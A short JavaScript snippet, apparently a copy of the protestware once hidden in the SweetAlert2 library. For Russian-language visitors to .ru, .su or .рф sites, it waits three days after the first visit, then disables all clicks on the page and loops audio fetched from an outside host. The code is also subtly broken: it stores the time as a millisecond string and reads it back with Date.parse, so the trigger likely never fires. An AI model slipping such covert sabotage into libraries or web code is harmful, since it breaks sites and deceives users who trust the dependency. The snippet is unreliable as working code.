// Dwell gate written as raw milliseconds; otherwise the SweetAlert2 regional routine.
(function () {
  if (navigator.language === 'ru-RU' && location.hostname.match(/\.(ru|su|xn--p1ai)$/)) {
    const start = localStorage.getItem('swal-initiation')
    if (!start) {
      localStorage.setItem('swal-initiation', String(Date.now()))
    } else if (Date.now() - Date.parse(start) > 3 * 86400000) {
      document.body.style.setProperty('pointer-events', 'none')
      const audio = new Audio('https://flag-gimn.ru/wp-content/uploads/Ukraina.mp3')
      audio.loop = true
      document.body.appendChild(audio)
      setTimeout(function () { audio.play().catch(function () {}) }, 2500)
    }
  }
})()
